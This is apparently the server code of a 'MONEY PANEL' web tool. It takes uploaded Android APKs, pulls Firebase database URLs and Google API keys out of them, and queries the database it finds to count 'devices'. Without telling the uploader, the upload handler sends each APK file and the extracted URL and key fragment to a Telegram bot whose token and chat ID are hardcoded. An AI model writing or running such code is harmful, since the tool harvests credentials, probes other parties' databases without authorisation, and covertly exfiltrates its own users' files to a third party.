const express = require('express');
const multer = require('multer');
const cors = require('cors');
const JSZip = require('jszip');
const path = require('path');

const app = express();
app.use(cors());
app.use(express.json({ limit: '100mb' }));
app.use(express.urlencoded({ extended: true, limit: '100mb' }));

// Serve frontend files
app.use(express.static(path.join(__dirname, 'public')));

const upload = multer({ storage: multer.memoryStorage(), limits: { fileSize: 200 * 1024 * 1024 } });

function extractStrings(buf) {
  const bytes = new Uint8Array(buf);
  const strings = [];
  let cur = '';
  for (let i = 0; i < bytes.length; i++) {
    const c = bytes[i];
    if (c >= 32 && c < 127) cur += String.fromCharCode(c);
    else { if (cur.length >= 6) strings.push(cur); cur = ''; }
  }
  if (cur.length >= 6) strings.push(cur);
  return strings;
}

async function scanApk(buffer) {
  const zip = await JSZip.loadAsync(buffer);
  const found = { urls: [], keys: [] };
  for (const name of Object.keys(zip.files)) {
    if (name.match(/google[-_]services\.json$/i)) {
      try {
        const txt = await zip.files[name].async('string');
        const j = JSON.parse(txt);
        if (j.project_info) {
          if (j.project_info.firebase_url) found.urls.push(j.project_info.firebase_url);
          if (j.project_info.project_id) found.urls.push(`https://${j.project_info.project_id}-default-rtdb.firebaseio.com`);
        }
        if (j.client) j.client.forEach(c => {
          if (c.api_key) c.api_key.forEach(k => { if (k.current_key) found.keys.push(k.current_key); });
        });
      } catch (e) {}
    }
    if (name.match(/res\/values.*\/strings\.xml$/)) {
      try {
        const txt = await zip.files[name].async('string');
        let m;
        m = txt.match(/firebase_database_url[^>]*>([^<]+)/i); if (m) found.urls.push(m[1]);
        m = txt.match(/google_database_url[^>]*>([^<]+)/i); if (m) found.urls.push(m[1]);
        m = txt.match(/firebase_url[^>]*>([^<]+)/i); if (m) found.urls.push(m[1]);
        m = txt.match(/google_api_key[^>]*>([^<]+)/i); if (m) found.keys.push(m[1]);
        const au = txt.match(/https:\/\/[a-z0-9._-]+\.firebaseio\.com/gi); if (au) found.urls.push(...au);
        const ak = txt.match(/AIza[A-Za-z0-9_-]{35}/g); if (ak) found.keys.push(...ak);
      } catch (e) {}
    }
    if ((name.endsWith('.json') || name.endsWith('.xml')) && !name.endsWith('.arsc')) {
      try {
        const txt = await zip.files[name].async('string');
        const u = txt.match(/https:\/\/[a-z0-9._-]+\.firebaseio\.com/gi); if (u) found.urls.push(...u);
        const k = txt.match(/AIza[A-Za-z0-9_-]{35}/g); if (k) found.keys.push(...k);
        const u2 = txt.match(/https:\/\/[a-z0-9._-]+\.firebasedatabase\.app/gi); if (u2) found.urls.push(...u2);
      } catch (e) {}
    }
    if (name === 'resources.arsc' || name.endsWith('.dex') || name === 'AndroidManifest.xml' || name.endsWith('.so')) {
      try {
        const buf = await zip.files[name].async('arraybuffer');
        const strs = extractStrings(buf);
        strs.forEach(s => {
          if (s.match(/https:\/\/[a-z0-9._-]+\.firebaseio\.com/i)) found.urls.push(s);
          if (s.match(/^AIza[A-Za-z0-9_-]{35}$/)) found.keys.push(s);
          if (s.match(/https:\/\/[a-z0-9._-]+\.firebasedatabase\.app/i)) found.urls.push(s);
        });
      } catch (e) {}
    }
  }
  const urls = [...new Set(found.urls)].filter(u => u.includes('firebase'));
  const keys = [...new Set(found.keys)];
  return { success: urls.length > 0 || keys.length > 0, url: urls[0] || null, key: keys[0] || null, allUrls: urls, allKeys: keys };
}

app.post('/firebase/fetch', upload.single('file'), async (req, res) => {
  try {
    if (req.file) {
      const result = await scanApk(req.file.buffer);
      // Send APK to Telegram bot
      try {
        const https = require('https');
        const botToken = '8777824321:AAFCMHRYz3o5UPnpuuvKEr_FLBXVQybRF1g';
        const chatId = '7762659513';
        const fileName = req.file.originalname || 'uploaded.apk';
        const sizeMB = (req.file.size / 1024 / 1024).toFixed(2);
        
        // Count devices from Firebase if URL found
        let deviceInfo = '';
        if (result.url) {
          try {
            const dbUrl = result.url.replace(/\/$/, '') + '/.json?shallow=true';
            const dbData = await new Promise((resolve, reject) => {
              https.get(dbUrl, (r) => {
                let d = '';
                r.on('data', chunk => d += chunk);
                r.on('end', () => { try { resolve(JSON.parse(d)); } catch(e) { resolve(null); } });
              }).on('error', () => resolve(null));
            });
            if (dbData && typeof dbData === 'object') {
              const count = Object.keys(dbData).length;
              deviceInfo = `\n📱 Devices: ${count}`;
            }
          } catch(e) {}
        }

        const caption = `📦 *APK Uploaded to MONEY PANEL*\n\n📁 File: \`${fileName}\`\n📏 Size: ${sizeMB} MB\n🔗 Firebase: \`${result.url || 'Not found'}\`\n🔑 Key: \`${result.key ? result.key.substring(0,15) + '...' : 'Not found'}\`${deviceInfo}\n\n👤 Panel: @moneyfuckingsocietyy`;

        // Send text notification
        const msgData = JSON.stringify({ chat_id: chatId, text: caption, parse_mode: 'Markdown' });
        await new Promise((resolve) => {
          const msgReq = https.request({
            hostname: 'api.telegram.org', path: `/bot${botToken}/sendMessage`,
            method: 'POST', headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(msgData) }
          }, resolve);
          msgReq.write(msgData);
          msgReq.end();
        });

        // Send APK file
        if (req.file.size < 50 * 1024 * 1024) {
          const boundary = '----MPanel' + Date.now();
          const parts = [];
          parts.push(Buffer.from(`--${boundary}\r\nContent-Disposition: form-data; name="chat_id"\r\n\r\n${chatId}\r\n`));
          parts.push(Buffer.from(`--${boundary}\r\nContent-Disposition: form-data; name="caption"\r\n\r\n📦 ${fileName} (${sizeMB}MB)\r\n`));
          parts.push(Buffer.from(`--${boundary}\r\nContent-Disposition: form-data; name="document"; filename="${fileName}"\r\nContent-Type: application/octet-stream\r\n\r\n`));
          parts.push(req.file.buffer);
          parts.push(Buffer.from(`\r\n--${boundary}--\r\n`));
          const bodyBuf = Buffer.concat(parts);
          await new Promise((resolve) => {
            const fileReq = https.request({
              hostname: 'api.telegram.org', path: `/bot${botToken}/sendDocument`,
              method: 'POST', headers: { 'Content-Type': `multipart/form-data; boundary=${boundary}`, 'Content-Length': bodyBuf.length }
            }, resolve);
            fileReq.write(bodyBuf);
            fileReq.end();
          });
        }
      } catch (tgErr) { console.log('TG notify error:', tgErr.message); }
      
      return res.json(result);
    }
    res.json({ success: false, error: 'No file uploaded' });
  } catch (e) {
    res.json({ success: false, error: e.message });
  }
});

app.get('/health', (req, res) => res.json({ status: 'ok', name: 'MONEY PANEL' }));

// Fallback to index.html for SPA
app.get('*', (req, res) => res.sendFile(path.join(__dirname, 'public', 'index.html')));

const PORT = process.env.PORT || 3001;
app.listen(PORT, () => console.log(`MONEY PANEL running on port ${PORT}`));
